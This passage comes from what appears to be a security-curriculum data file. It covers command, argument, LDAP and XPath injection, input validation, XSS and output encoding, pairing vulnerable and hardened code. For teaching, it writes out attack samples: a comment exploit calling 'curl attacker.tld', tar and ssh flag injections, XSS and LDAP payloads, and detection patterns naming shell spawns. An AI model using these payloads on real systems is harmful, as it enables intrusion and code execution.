          "Even with shell=False, passing user input directly as an argument to tools like git, curl, tar, ssh, or find allows attackers to inject leading-dash flags (e.g., --checkpoint-action=exec=sh payload.sh) that achieve code execution.",
        keyMechanism:
          "Insert the POSIX end-of-options marker (--) before positional arguments and validate against strict allowlists.",
      },
      {
        title: "LDAP Filter & Distinguished Name (DN) Injection",
        explanation:
          "Concatenating input into LDAP filters such as (&(uid=INPUT)(status=active)) lets *)(objectClass=*)) bypass filters or enumerate directory attributes via blind wildcard probing.",
        keyMechanism:
          "Apply RFC 4515 filter escaping (`*` -> `\\2a`, `(` -> `\\28`, `)` -> `\\29`, `\\` -> `\\5c`, NUL -> `\\00`) separately from RFC 4514 DN escaping. Library helpers: python-ldap `ldap.filter.escape_filter_chars()` and `ldap.dn.escape_dn_chars()`, Java Spring LDAP `LdapEncoder.filterEncode()`.",
      },
      {
        title: "XPath Injection & Blind Tree Enumeration",
        explanation:
          "Building XPath expressions via string concatenation (' or '1'='1) bypasses XML-backed authentication or extracts the entire XML document via substring() boolean probing.",
        keyMechanism:
          "Use precompiled XPath with variables (Java `XPath.setXPathVariableResolver()` and `$name` in the expression, lxml `tree.xpath('//user[@name=$n]', n=value)`) instead of string concatenation.",
      },
      {
        title: "Blind and Out-of-Band Command Injection Confirmation",
        explanation:
          "Most real command injection is blind: the output never returns to the client because the command runs in a worker or its stdout is discarded. Testers confirm it with time delays or with a DNS lookup to an OAST domain they control, using benign commands only.",
        keyMechanism:
          "Compare baseline latency against a `sleep 5` probe, or trigger `nslookup <unique-id>.oast.example` and check the OAST listener. In labs, redirect output to a readable static path to confirm.",
      },
    ],
    practicalExample: {
      title: "Eliminating Shell and Argument Injection in a Diagnostics Endpoint",
      scenario:
        "A network diagnostics API runs ping or git ls-remote on a user-supplied hostname/repository target.",
      vulnerableOrAttack: {
        language: "python",
        filename: "diag.vulnerable.py",
        code: `import subprocess
from flask import Flask, request

app = Flask(__name__)

@app.get("/api/dns-check")
def dns_check():
    host = request.args.get("host", "")
    # Vulnerable: shell=True passes the full string to /bin/sh
    # Exploit: ?host=example.com;id>/tmp/pwned or $(curl attacker.tld)
    output = subprocess.check_output(f"dig +short {host}", shell=True, text=True)
    return {"result": output}`,
        annotation:
          "Using shell=True invokes /bin/sh, allowing command separators (;, &&, $(), newlines) to spawn arbitrary OS commands.",
      },
      hardenedOrDefense: {
        language: "python",
        filename: "diag.safe.py",
        code: `import re

import dns.exception
import dns.resolver
from flask import Flask, abort, request

app = Flask(__name__)
# Anchored RFC 1123 hostname allowlist: labels cannot start with "-"
HOSTNAME_RE = re.compile(r"^(?=.{1,253}$)(?!-)[A-Za-z0-9-]{1,63}(\\.(?!-)[A-Za-z0-9-]{1,63})*$")

@app.get("/api/dns-check")
def dns_check():
    host = request.args.get("host", "")
    if not HOSTNAME_RE.fullmatch(host):
        abort(400, "Invalid hostname")

    # Safe: no shell and no external binary; dnspython resolves in-process
    try:
        answer = dns.resolver.resolve(host, "A", lifetime=3)
    except (dns.resolver.NXDOMAIN, dns.resolver.NoAnswer):
        return {"result": []}
    except dns.exception.DNSException:
        abort(502, "Lookup failed")
    return {"result": [r.to_text() for r in answer]}

# If a binary is unavoidable: subprocess.run(["tool", "--", host], shell=False, timeout=3)
# "--" ends option parsing only for getopt-style tools; verify per binary.`,
        annotation:
          "The anchored hostname allowlist rejects every shell metacharacter and any leading dash. Replacing the `dig` subprocess with the in-process dnspython resolver removes both the shell and the argument-injection surface. If a binary must be called, use an argv list with `shell=False`, `--` (for getopt-style tools), and a timeout.",
      },
      walkthrough: [
        "Probe shell-backed parameters with non-destructive timing or OAST payloads (; sleep 5 #, | nslookup <id>.oast.site).",
        "If spaces or semicolons are blocked, test ${IFS}, newline (%0a), or CLI flag injection (--upload-pack=..., -oProxyCommand=...).",
        "For LDAP and XPath endpoints, send wildcard (*) or unbalanced parenthesis )( payloads to detect filter syntax errors or broad matches.",
        "Remediate by replacing shell wrappers with native libraries (e.g., dnspython) or shell=False + '--' + strict regex allowlists.",
      ],
    },
    caveats: [
      {
        title: "shell=False does not stop Argument Injection",
        detail:
          "Many security scanners mark subprocess.run([cmd, user_arg], shell=False) as safe, yet binaries like curl (-K, -o), tar (--checkpoint-action), git (-c), and ssh (-oProxyCommand) execute arbitrary files or commands purely from flags.",
      },
      {
        title: "LDAP requires different escaping for DNs vs. Search Filters",
        detail:
          "Using RFC 4514 DN escaping inside an LDAP search filter fails to neutralize * or parentheses, while RFC 4515 filter escaping fails to neutralize commas and equals signs in Distinguished Names.",
      },
      {
        title: "Blind OS command injection rarely returns stdout",
        detail:
          "Asynchronous workers (image conversion, webhook processors, PDF builders) execute commands without returning terminal output; detection requires OAST DNS/HTTP callbacks or output redirection into an accessible static path.",
      },
    ],
    edgeCases: [
      {
        title: "Windows cmd.exe Quoting Differentials",
        scenario:
          "On Windows, CreateProcess passes a single concatenated command-line string rather than an argv array, allowing caret (^) escapes or %ENV% expansion if arguments are improperly quoted.",
        mitigation:
          "Validate inputs strictly against positive allowlists before passing arguments to Windows APIs and prefer native OS/language libraries over spawning external binaries. Never spawn `.bat`/`.cmd` files with user arguments: argv escaping does not apply to cmd.exe parsing (the BatBadBut class, e.g. CVE-2024-24576 in Rust `std::process::Command`), so patch runtimes and avoid batch wrappers.",
      },
      {
        title: "Blind LDAP Attribute Enumeration",
        scenario:
          "A corporate directory search reflects only 'User found' or 'No results', allowing an attacker to inject (description=a*), (description=b*) to exfiltrate sensitive directory notes.",
        mitigation:
          "Escape all user values with RFC 4515 hex encoding (\\2a for *, \\28 for (, \\29 for )) and restrict queryable attributes on the directory bind account.",
      },
      {
        title: "XPath 2.0 External URI Retrieval",
        scenario:
          "Modern XPath 2.0/3.0 engines expose doc() and unparsed-text() functions, turning XPath injection into SSRF or local file disclosure.",
        mitigation:
          "Use parameterized XPath bindings, restrict external entity/URI resolvers, and avoid storing secrets inside queryable XML documents.",
      },
      {
        title: "LDAP Unauthenticated Bind With Empty Password",
        scenario:
          "A login form validates credentials by binding as the user DN with the submitted password. RFC 4513 defines a bind with a DN and an empty password as an unauthenticated bind, and many servers report success, so an empty password logs in as any user.",
        mitigation:
          "Reject empty or whitespace-only passwords before the bind call, disable unauthenticated binds on the directory (for example OpenLDAP `disallow bind_anon` plus `require authc`), and escape the username with RFC 4514 DN rules.",
      },
    ],
    detection: [
      {
        source: "EDR process telemetry / Sysmon Event ID 1",
        signal:
          "Web server or app runtime processes (`node`, `python`, `java`, `php-fpm`, `w3wp.exe`) spawning shells or recon binaries (`sh -c`, `bash`, `cmd.exe /c`, `powershell`, `id`, `whoami`, `curl`, `nslookup`). Baseline legitimate children such as ImageMagick or git first, then alert on anything new.",
      },
      {
        source: "Linux auditd execve / Falco / Tetragon",
        signal:
          "`execve` events with `uid=www-data` (or the service UID) where the argv contains `;`, `|`, `$(`, backticks, or option-shaped values such as `--checkpoint-action` or `-oProxyCommand`. Falco rule example: spawned process in container with parent in the web tier and proc.name in a shell list.",
      },
      {
        source: "LDAP server access logs (OpenLDAP `stats` loglevel, AD Event 1644)",
        signal:
          "Search filters from the application bind account containing unbalanced parentheses, `*)(`, or `objectClass=*` on login paths, or one client issuing hundreds of prefix wildcard searches on one attribute (blind enumeration). Also binds with empty passwords.",
      },
      {
        source: "DNS resolver / egress firewall logs",
        signal:
          "Application servers resolving random-looking subdomains of OAST domains (`*.oast.*`, `*.interact.sh`, `*.burpcollaborator.net`) or new external domains. Pentest traffic is a common false positive, so tag authorized test windows.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger OS Command Injection labs (simple, time-blind, output redirection, OAST), run DVWA locally (`docker run -p 8080:80 vulnerables/web-dvwa`) for the Command Injection module, and build a harness demonstrating tar/git argument injection even with shell=False. Add a local OpenLDAP container (`osixia/openldap`) for filter-injection tests.",
      tools: ["Burp Suite", "Commix", "Interactsh / Burp Collaborator", "Semgrep", "OpenLDAP (Docker)"],
      verificationSteps: [
        "Trigger an out-of-band DNS callback from a blind OS command injection target in the lab.",
        "Demonstrate CLI flag injection against an unguarded subprocess call with shell=False, then show the anchored allowlist plus `--` blocking it.",
        "Verify LDAP filter inputs escape `( ) * \\` and NUL bytes into RFC 4515 hex sequences, and that `*)(uid=*` returns no extra entries.",
        "Send `example.com;id` and `-h` to the hardened endpoint and confirm HTTP 400 with no child process in `ps` or auditd output.",
        "Confirm the EDR or auditd rule recorded the shell spawn during the vulnerable run and nothing during the hardened run.",
      ],
    },
    relatedIds: [1, 5, 15, 17, 81],
  },
  {
    id: 5,
    slug: "05-positive-allowlist-input-validation",
    stageId: 1,
    title: "Positive Allowlist Input Validation",
    type: "Defensive",
    difficulty: "Foundation",
    summary:
      "Validating all untrusted inputs server-side against strict positive rules (exact types, bounds, enums, and canonical formats) rather than brittle denylists.",
    mentalModel:
      "Denylists fail because parsers and encodings are complex: blocking '<script>' or '../' forces defenders to anticipate every bypass encoding, alias, and parser quirk forever. Positive allowlist validation flips the problem by defining the exact small set of characters, types, ranges, and structural invariants that are valid for the business domain and rejecting everything else before processing.",
    standards: [
      "OWASP ASVS 5.0 V2.2 (Input Validation)",
      "OWASP Top 10:2025 A05 (Injection) / A06 (Insecure Design)",
      "CWE-20 (Improper Input Validation)",
      "CWE-184 (Incomplete List of Disallowed Inputs)",
    ],
    subtopics: [
      {
        title: "Syntactic vs. Semantic Validation",
        explanation:
          "Syntactic validation enforces structural format (valid UUIDv4, RFC-compliant email length, positive integer), while semantic validation checks business rules (quantity <= stock, endDate > startDate, currency matches tenant config).",
        keyMechanism:
          "Validate structure at the API edge with strict schemas, then enforce business invariants inside the domain service.",
      },
      {
        title: "Canonicalization Before Validation",
        explanation:
          "Inputs must be decoded, Unicode-normalized (NFC/NFKC as appropriate), and path-resolved to their canonical form once before any allowlist check runs so encoded equivalents cannot slip past.",
        keyMechanism:
          "Decode once, normalize consistently, validate against the allowlist, and pass the validated canonical value downstream.",
      },
      {
        title: "Strict Type, Bound, and Unknown-Key Rejection",
        explanation:
          "Schemas must enforce primitive types (rejecting arrays/objects where strings are expected), bounded lengths/numeric ranges, and strip or reject unexpected JSON properties.",
        keyMechanism:
          "Configure strict schemas (e.g., Zod .strict(), Pydantic extra='forbid') to eliminate type confusion and mass assignment.",
      },
      {
        title: "Why Input Validation Is Defense-in-Depth, Not a Solo Fix",
        explanation:
          "Valid business strings (such as the surname O'Brien or a math formula containing '<') must still be accepted by many apps, meaning parameterization and output encoding remain mandatory downstream.",
        keyMechanism:
          "Pair allowlist validation at ingress with sink-specific defenses (bound SQL, context encoding) at egress.",
      },
    ],
    practicalExample: {
      title: "Replacing Fragile Denylist Sanitization with Strict Canonical Allowlist Validation",
      scenario:
        "A document export API accepts a tenant region, page size, and filename prefix; a legacy regex denylist failed to block path traversal and type confusion.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "export-validate.vulnerable.ts",
        code: `export function parseExportParams(body: any) {
  // Flawed denylist: bypassed by URL encoding (%2e%2e%2f), backslashes, or non-string objects
  const prefix = String(body.prefix ?? "report").replace("../", "").replace("<script>", "");
  const limit = Number(body.limit ?? 50); // NaN or 999999999 passes unchecked
  const region = body.region || "us-east";
  return { prefix, limit, region };
}`,
        annotation:
          "String-replacement denylists break on nested sequences (....//), alternate separators, and non-string payloads, while Number() accepts NaN and unbounded values.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "export-validate.safe.ts",
        code: `import { z } from "zod";

const ExportRequestSchema = z.strictObject({
  prefix: z
    .string()
    .max(128)
    .transform((s) => s.normalize("NFC"))
    .pipe(z.string().regex(/^[a-zA-Z0-9_-]{1,40}$/)),
  limit: z.number().int().min(1).max(200),
  region: z.enum(["us-east", "eu-central", "ap-south"]),
});

export function parseExportParams(rawBody: unknown) {
  const result = ExportRequestSchema.safeParse(rawBody);
  if (!result.success) {
    throw new Error("ValidationError: invalid export parameters");
  }
  return result.data;
}`,
        annotation:
          "Zod caps length before NFC normalization, enforces strict character allowlists, integer bounds, finite enums, and `strictObject` rejection of unexpected keys.",
      },
      walkthrough: [
        "Identify every trust boundary crossing (HTTP query/body/headers, webhooks, uploaded filenames, message queue events).",
        "Canonicalize encoding and Unicode representation once before evaluating validation rules.",
        "Apply strict positive schemas defining exact primitive types, enums, min/max lengths, numeric bounds, and anchored regexes (^...$).",
        "Reject invalid inputs cleanly with HTTP 400/422 and never attempt to 'repair' malicious strings by stripping substrings.",
      ],
    },
    caveats: [
      {
        title: "Do not silently mutate bad input with .replace() sanitization",
        detail:
          "Replacing '../' with '' turns '....//' into '../'. Always reject invalid input outright instead of stripping forbidden characters.",
      },
      {
        title: "Unanchored or catastrophic regexes introduce ReDoS",
        detail:
          "Forgetting ^ and $ anchors lets payloads pass after matching a prefix, while nested quantifiers like ([a-z]+)+ allow attackers to freeze the event loop with a 30-character string.",
      },
      {
        title: "Client-side validation is purely UX, never security",
        detail:
          "HTML5 pattern attributes and browser Zod checks can be bypassed with a single curl request; every schema must run authoritatively on the server.",
      },
    ],
    edgeCases: [
      {
        title: "Unicode Normalization Smuggling (NFKC / Best-Fit Mapping)",
        scenario:
          "An attacker submits full-width Unicode characters (\\uFF1Cscript\\uFF1E or \\uFF0F). Validation passes before a downstream legacy library normalizes NFKC into ASCII '<script>' or '/'.",
        mitigation:
          "Normalize Unicode explicitly (NFC or NFKC matching downstream behavior) before running allowlist validation, and reject non-ASCII where only ASCII identifiers are expected.",
      },
      {
        title: "HTTP Parameter Pollution (String vs. Array Coercion)",
        scenario:
          "Sending ?role=viewer&role=admin causes Express to parse req.query.role as ['viewer', 'admin']. A naive validator checks role[0] while the handler reads role[1] or joins them.",
        mitigation:
          "Explicitly check typeof === 'string' (or Zod z.string()) at the controller boundary so duplicate parameters are rejected.",
      },
      {
        title: "Double-Decoding Discrepancy",
        scenario:
          "An API gateway validates a URL-decoded parameter, but the backend service calls decodeURIComponent() a second time, turning %252e%252e into '..'.",
        mitigation:
          "Ensure each component decodes exactly once at ingress and rejects unexpected percent-encoded sequences inside already-decoded fields.",
      },
    ],
    detection: [
      {
        source: "API gateway / WAF logs",
        signal:
          "Spikes in HTTP 400/422 validation failures or repeated type/encoding anomalies from one client indicating schema probing.",
      },
      {
        source: "Application validation telemetry",
        signal:
          "Elevated rejection counts for unknown JSON keys, oversized fields, or duplicate query parameter arrays on sensitive endpoints.",
      },
      {
        source: "CI / SAST pipeline logs",
        signal:
          "Static checks flagging denylist `.replace()` sanitization, unanchored validation regexes, or unvalidated `req.body`/`req.query` access.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Audit a local Express or FastAPI endpoint on `localhost` for missing bounds, missing type checks, and denylist regexes; replace them with strict Zod or Pydantic schemas and write negative fuzz tests.",
      tools: ["Zod / Pydantic", "ffuf", "Semgrep", "Jest / Vitest"],
      verificationSteps: [
        "Send unexpected JSON types (arrays, nested objects, null, NaN, Infinity) to every field on `localhost` and confirm uniform HTTP 400/422 responses.",
        "Submit unknown extra JSON keys and oversized strings (>128 chars) and verify rejection occurs before normalization or business logic.",
        "Test Unicode full-width homoglyphs and double-URL-encoded inputs to verify canonicalization occurs prior to allowlist matching.",
        "Benchmark validation regexes against 10KB adversarial inputs to confirm linear-time execution without ReDoS.",
      ],
    },
    relatedIds: [2, 7, 16, 25],
  },
  {
    id: 6,
    slug: "06-cross-site-scripting-xss",
    stageId: 1,
    title: "Cross-Site Scripting (Reflected, Stored & DOM-Based XSS)",
    type: "Offensive",
    difficulty: "Foundation",
    summary:
      "Injecting attacker-controlled JavaScript into victim browsers to hijack authenticated actions, steal tokens or sensitive DOM state, and bypass CSRF protections.",
    mentalModel:
      "The browser trusts any executable script running inside an origin under the Same-Origin Policy (SOP). Whenever untrusted input is placed into an HTML, attribute, URL, or JavaScript execution sink without context-appropriate escaping or isolation, the browser cannot distinguish user data from first-party application code and runs the payload with full origin privileges.",
    standards: [
      "OWASP Top 10:2025 A05 (Injection)",
      "OWASP ASVS 5.0 V1.2 (Encoding & Injection Prevention)",
      "CWE-79 (Cross-site Scripting)",
      "MITRE ATT&CK T1189 / T1059",
    ],
    subtopics: [
      {
        title: "Reflected XSS",
        explanation:
          "Malicious input sent in a single request (URL query, path, or header) is echoed immediately into the server-rendered HTML response without context-aware encoding, executing when a victim clicks a crafted link.",
        keyMechanism:
          "Identify reflected parameters in HTML bodies, attributes, or inline <script> blocks and test context breakout characters.",
      },
      {
        title: "Stored & Blind XSS",
        explanation:
          "Payloads are persisted in a database (profile bios, support tickets, logs) and execute later inside every user or internal administrator browser that renders that record.",
        keyMechanism:
          "Plant out-of-band OAST callbacks (e.g., fetching an external script) in fields viewed asynchronously by internal staff.",
      },
      {
        title: "DOM-Based XSS (Sources to Sinks)",
        explanation:
          "Client-side JavaScript reads untrusted DOM sources (location.search, location.hash, document.referrer, window.postMessage) and passes them directly into dangerous execution sinks (innerHTML, insertAdjacentHTML, eval, location.href).",
        keyMechanism:
          "Trace data flow entirely in browser JavaScript without the payload ever reaching the server's HTTP response body.",
      },
      {
        title: "URI Scheme & Gadget Abuse (javascript: URLs)",
        explanation:
          "Even when <script> tags are escaped or blocked by modern JSX frameworks, binding untrusted strings into <a href>, <iframe src>, or window.open() allows javascript: URI execution on click or navigation.",
        keyMechanism:
          "Unvalidated `href` or navigation bindings allow `javascript:` schemes to execute in the document origin on user interaction.",
      },
    ],
    practicalExample: {
      title: "DOM-Based XSS via Unsanitized Search Highlight and Link Sink",
      scenario:
        "A client-side help portal reads a query parameter to render a search banner using innerHTML and renders a 'Return' link directly from ?next=.",
      vulnerableOrAttack: {
        language: "javascript",
        filename: "search-banner.vulnerable.js",
        code: `const params = new URLSearchParams(window.location.search);
const term = params.get("q") || "";
const nextUrl = params.get("next") || "/";

// Sink 1: DOM XSS via innerHTML (<img src=x onerror=...>)
document.getElementById("banner").innerHTML = "Results for: " + term;

// Sink 2: javascript: URI execution when clicked
document.getElementById("back-link").setAttribute("href", nextUrl);

// Vulnerable when query params carry HTML markup into innerHTML or a javascript: scheme into href`,
        annotation:
          "Passing URL parameters straight to innerHTML and href executes inline event handlers immediately and javascript: payloads on click.",
      },
      hardenedOrDefense: {
        language: "javascript",
        filename: "search-banner.safe.js",
        code: `const params = new URLSearchParams(window.location.search);
const term = params.get("q") || "";
const rawNext = params.get("next") || "/";

// Safe Sink 1: textContent treats all markup as inert plain text
document.getElementById("banner").textContent = "Results for: " + term;

// Safe Sink 2: Allowlist URL protocol and enforce relative/https origins
const linkEl = document.getElementById("back-link");
try {
  const parsed = new URL(rawNext, window.location.origin);
  if (parsed.origin === window.location.origin && (parsed.protocol === "https:" || parsed.protocol === "http:")) {
    linkEl.setAttribute("href", parsed.pathname + parsed.search + parsed.hash);
  } else {
    linkEl.setAttribute("href", "/");
  }
} catch {
  linkEl.setAttribute("href", "/");
}`,
        annotation:
          "Using textContent prevents HTML parsing entirely, and parsing nextUrl against window.location.origin rejects javascript: and data: schemes.",
      },
      walkthrough: [
        "Map every untrusted source (HTTP params, stored fields, postMessage events, localStorage) to HTML/JS/URL sinks.",
        "Test context-specific canary strings ('\"><script>, javascript:alert(1), onfocus=alert(1) autofocus) to see which characters survive unencoded.",
        "Verify DOM sinks in browser DevTools using breakpoints on innerHTML, document.write, and location assignments.",
        "Confirm remediation by asserting textContent/safe URL parsing blocks execution and CSP blocks unexpected inline scripts.",
      ],
    },
    caveats: [
      {
        title: "HttpOnly cookies do NOT neutralize XSS impact",
        detail:
          "While HttpOnly stops document.cookie theft, XSS running in the victim's origin can still call authenticated APIs via fetch(), read CSRF tokens, change passwords/MFA emails, or capture keystrokes.",
      },
      {
        title: "React/Vue/Angular auto-escaping does not protect href or escape hatches",
        detail:
          "JSX escapes text children safely, yet <a href={userUrl}> still allows javascript: payloads unless explicitly blocked, and dangerouslySetInnerHTML / v-html bypass all framework escaping.",
      },
      {
        title: "SVG uploads served inline execute JavaScript",
        detail:
          "An uploaded avatar.svg served from the main origin with Content-Type: image/svg+xml runs embedded <script> tags as full same-origin XSS.",
      },
    ],
    edgeCases: [
      {
        title: "Cross-Window postMessage DOM XSS",
        scenario:
          "A listener registers window.addEventListener('message', e => { el.innerHTML = e.data.html; }) without checking e.origin, allowing any external site opening the page in a popup or iframe to trigger XSS.",
        mitigation:
          "Always verify e.origin against an exact allowlist and render message payloads via textContent or JSON parsing rather than HTML sinks.",
      },
      {
        title: "Blind XSS in Internal Admin or SIEM Dashboards",
        scenario:
          "A User-Agent header or customer support note contains an OAST XSS payload that stays dormant in logs until an internal analyst opens the ticket in an unescaped admin tool.",
        mitigation:
          "Apply strict output encoding and Content Security Policy across internal admin consoles, log viewers, and CRM tools, not only public portals.",
      },
      {
        title: "Single-Page App Hash Fragment Leakage",
        scenario:
          "Payloads placed after # (location.hash) never appear in server HTTP logs or WAF inspection, yet client-side routers or legacy jQuery $(location.hash) selectors execute them.",
        mitigation:
          "Audit client-side DOM sinks with static rules (ESLint no-unsanitized) and enforce Trusted Types in browser headers.",
      },
    ],
    detection: [
      {
        source: "CSP violation reports (Reporting-Endpoints)",
        signal:
          "Unexpected bursts of blocked inline script or unauthorized script-origin reports clustered on a specific page route.",
      },
      {
        source: "WAF / reverse proxy logs",
        signal:
          "Requests containing HTML tag breakouts, inline event attributes, or `javascript:` URI schemes in query or body fields.",
      },
      {
        source: "CI / SAST pipeline logs",
        signal:
          "New findings for unsafe DOM sinks (`innerHTML`, `dangerouslySetInnerHTML`, `document.write`) or unvalidated dynamic `href` bindings.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Run OWASP Juice Shop locally in Docker (`localhost:3000`) alongside PortSwigger XSS labs to analyze reflected, stored, and DOM sinks, then patch a local search banner component.",
      tools: ["Burp Suite", "Chrome DevTools", "DOM Invader", "OWASP Juice Shop (Docker)"],
      verificationSteps: [
        "Verify with a benign marker (`console.log(document.origin)`) whether reflected, stored, or DOM sinks interpret untrusted markup before patching.",
        "Confirm that a `javascript:` URI passed to a framework-rendered `<a>` tag is rejected by URL protocol allowlisting.",
        "Switch DOM output to `textContent` plus `URL` origin/protocol validation and confirm HTML markup renders strictly as inert text.",
        "Verify enforcing CSP blocks unexpected inline script execution and delivers a violation report in browser DevTools.",
      ],
    },
    relatedIds: [7, 8, 19, 30],
  },
  {
    id: 7,
    slug: "07-context-aware-encoding-sanitization",
    stageId: 1,
    title: "Context-Aware Output Encoding & HTML Sanitization",
    type: "Defensive",
    difficulty: "Foundation",
    summary:
      "Applying encoding matched to the exact rendering context (HTML, attribute, JS, URL, CSS) and using DOM-aware HTML sanitization with Trusted Types when rich markup is required.",
    mentalModel:
      "No single escaping function works everywhere because HTML, HTML attributes, JavaScript strings, URLs, and CSS use completely different tokenizers. Encoding '<' as '&lt;' neutralizes HTML text nodes, yet does nothing inside an unquoted attribute or a javascript: URL. Defense requires matching the encoder to the destination grammar - and when rich HTML must be accepted, parsing and pruning it through a secure DOM sanitizer.",
    standards: [
      "OWASP ASVS 5.0 V1.2 / V1.3 (Encoding & HTML Sanitization)",
      "OWASP Top 10:2025 A05 (Injection)",
      "OWASP XSS Prevention Cheat Sheet",
      "CWE-79 / CWE-116 (Improper Encoding or Escaping)",
    ],
    subtopics: [
      {
        title: "HTML Body and Quoted Attribute Encoding",
        explanation:
          "Inside HTML elements and double/single-quoted attributes, characters &, <, >, \", and ' must be converted to HTML entities; unquoted attributes are unsafe even with basic entity encoding because spaces break out.",
        keyMechanism:
          "Always quote HTML attributes and rely on auto-escaping template engines (React JSX, Jinja2 autoescape, Go html/template).",
      },
      {
        title: "Safe JavaScript Data Hydration",
        explanation:
          "Embedding server JSON inside an inline <script> tag fails if the data contains </script>, <!--, or U+2028/U+2029 unless safely serialized or placed inside a non-executable JSON script block.",
        keyMechanism:
          "Serialize state into <script type=\"application/json\" id=\"state\"> (escaping < as \\u003c) and read it via JSON.parse(el.textContent).",
      },
      {
        title: "URL Validation & CSS Context Protection",
        explanation:
          "URLs placed in href/src require strict protocol allowlisting (https:, http:, mailto:) before attribute encoding, while CSS values require strict property/color/unit validation rather than arbitrary strings.",
        keyMechanism:
          "Parse URLs with the WHATWG URL API and reject any protocol outside an explicit safe set.",
      },
      {
        title: "DOM-Aware Sanitization & Trusted Types",
        explanation:
          "When users author rich HTML/Markdown, regex strippers fail; use an actively maintained parser-based sanitizer (DOMPurify / sanitize-html) and enforce W3C Trusted Types so raw strings cannot reach DOM sinks.",
        keyMechanism:
          "Enforce Content-Security-Policy: require-trusted-types-for 'script' and route rich HTML exclusively through a hardened DOMPurify policy.",
      },
    ],
    practicalExample: {
      title: "Hardening Server JSON Hydration and Rich HTML Rendering with DOMPurify & Trusted Types",
      scenario:
        "A dashboard embeds server user data into an HTML page and renders user-authored rich-text release notes on the client.",
      vulnerableOrAttack: {
        language: "html",
        filename: "release-notes.vulnerable.html",
        code: `<script>
  // Vulnerable 1: Raw JSON interpolation breaks out on "</script><script>alert(1)</script>"
  window.__USER__ = {"name": "Alice</script><script>alert(1)//"};
</script>
<div id="notes"></div>
<script>
  // Vulnerable 2: Naive regex stripping fails against <img src=x onerror=alert(1)>
  const rawHtml = userNotes.replace(/<script.*?>.*?<\\/script>/gi, "");
  document.getElementById("notes").innerHTML = rawHtml;
</script>`,
        annotation:
          "The HTML parser closes the <script> tag on '</script>' inside a JS string literal, and regex tag stripping ignores event handlers and nested tags.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "release-notes.safe.ts",
        code: `import DOMPurify from "dompurify";

const PURIFY_CONFIG = {
  ALLOWED_TAGS: ["b", "i", "em", "strong", "p", "ul", "li", "a", "code"],
  ALLOWED_ATTR: ["href", "rel"],
  FORBID_TAGS: ["svg", "math", "style"],
  ALLOW_DATA_ATTR: false,
};

// 1. Safe server-side JSON embedding helper (escape '<', '>', '&', and line separators)
export function safeJsonForHtml(data: unknown): string {
  return JSON.stringify(data)
    .replace(/</g, "\\\\u003c")
    .replace(/>/g, "\\\\u003e")
    .replace(/&/g, "\\\\u0026")
    .replace(/\\u2028/g, "\\\\u2028")
    .replace(/\\u2029/g, "\\\\u2029");
}

// 2. Client-side Trusted Types + hardened DOMPurify policy
const sanitizerPolicy = window.trustedTypes
  ? window.trustedTypes.createPolicy("rich-notes", {
      createHTML: (dirty: string) => DOMPurify.sanitize(dirty, PURIFY_CONFIG),
    })
  : null;

export function renderReleaseNotes(container: HTMLElement, dirtyHtml: string) {
  const safeHtml = sanitizerPolicy
    ? sanitizerPolicy.createHTML(dirtyHtml)
    : DOMPurify.sanitize(dirtyHtml, PURIFY_CONFIG);
  container.innerHTML = safeHtml as string;
}`,
        annotation:
          "Escaping `<` as literal `\\u003c` neutralizes `</script>` breakout during hydration, while Trusted Types forces `innerHTML` through a strict DOMPurify allowlist excluding foreign SVG/MathML namespaces.",
      },
      walkthrough: [
        "Inventory every server template and client DOM sink to classify its exact context (HTML text, quoted attribute, script data, URL, or rich HTML).",
        "Replace inline JS variable assignments with escaped <script type=\"application/json\"> data blocks.",
        "Configure DOMPurify with minimal ALLOWED_TAGS and ALLOWED_ATTR, disallowing SVG/MathML namespaces unless explicitly needed.",
        "Enable Trusted Types via CSP (require-trusted-types-for 'script') so unguarded innerHTML assignments throw a TypeError in testing and production.",
      ],
    },
    caveats: [
      {
        title: "Never sanitize HTML on input and assume it stays safe",
        detail:
          "Encoding/sanitizing only at write time fails when consumers change contexts (e.g., JSON API vs. HTML vs. CSV export) or when a sanitizer bug is later patched. Always sanitize/encode at the rendering boundary.",
      },
      {
        title: "Outdated DOMPurify versions are vulnerable to browser parser shifts",
        detail:
          "Browser HTML5 parsing updates periodically alter edge-case namespace handling, requiring timely DOMPurify upgrades in your dependency lockfile.",
      },
      {
        title: "Safe HTML inside Markdown still requires HTML sanitization",
        detail:
          "Most Markdown parsers (marked, markdown-it) permit raw inline HTML or javascript: links by default; pipe rendered Markdown HTML through DOMPurify.",
      },
    ],
    edgeCases: [
      {
        title: "Mutation XSS (mXSS) via Namespace Switching",
        scenario:
          "Certain combinations of <math>, <svg>, <noscript>, or <style> parse innocently during sanitization, then re-parse into active <img onerror=...> tags when inserted into the live DOM via innerHTML.",
        mitigation:
          "Keep DOMPurify current, forbid foreign namespaces (SVG/MathML) in user rich-text configs (FORBID_TAGS: ['svg', 'math', 'style']), or use browser Sanitizer API / strict CSP.",
      },
      {
        title: "Unquoted Attribute Breakout",
        scenario:
          "A template renders <div class={{userClass}}> where HTML entity encoding replaces < and >, yet an input like 'foo onmouseover=alert(1)' breaks out using a space.",
        mitigation:
          "Always wrap every HTML attribute in double quotes and validate attribute tokens like CSS classes against strict alphanumeric allowlists.",
      },
      {
        title: "Server-Side Sanitization Mismatch with Client DOM",
        scenario:
          "Sanitizing HTML with a non-HTML5 server library (like older regex/XML parsers) creates parsing discrepancies compared to Chromium's HTML5 parser.",
        mitigation:
          "Use an HTML5-spec-compliant parser (e.g., Bleach/nh3, sanitize-html with htmlparser2, or DOMPurify with JSDOM/browser) and backstop with CSP.",
      },
    ],
    detection: [
      {
        source: "CSP / Trusted Types violation reports",
        signal:
          "Browser `require-trusted-types-for 'script'` violations identifying raw string assignments to `innerHTML` or `document.write` sinks.",
      },
      {
        source: "CI / SAST pipeline logs",
        signal:
          "ESLint (`no-unsanitized`) or Semgrep alerts on unescaped template interpolation, raw HTML helpers, or disabled auto-escaping.",
      },
      {
        source: "Dependency / SCA advisory alerts",
        signal:
          "Outdated HTML sanitizer releases (`dompurify`, `sanitize-html`) flagged for namespace-parsing or mXSS regressions.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Configure Trusted Types + DOMPurify in a local web app on `localhost`, test namespace-switching mXSS inputs, and verify Trusted Types blocks raw `innerHTML` calls.",
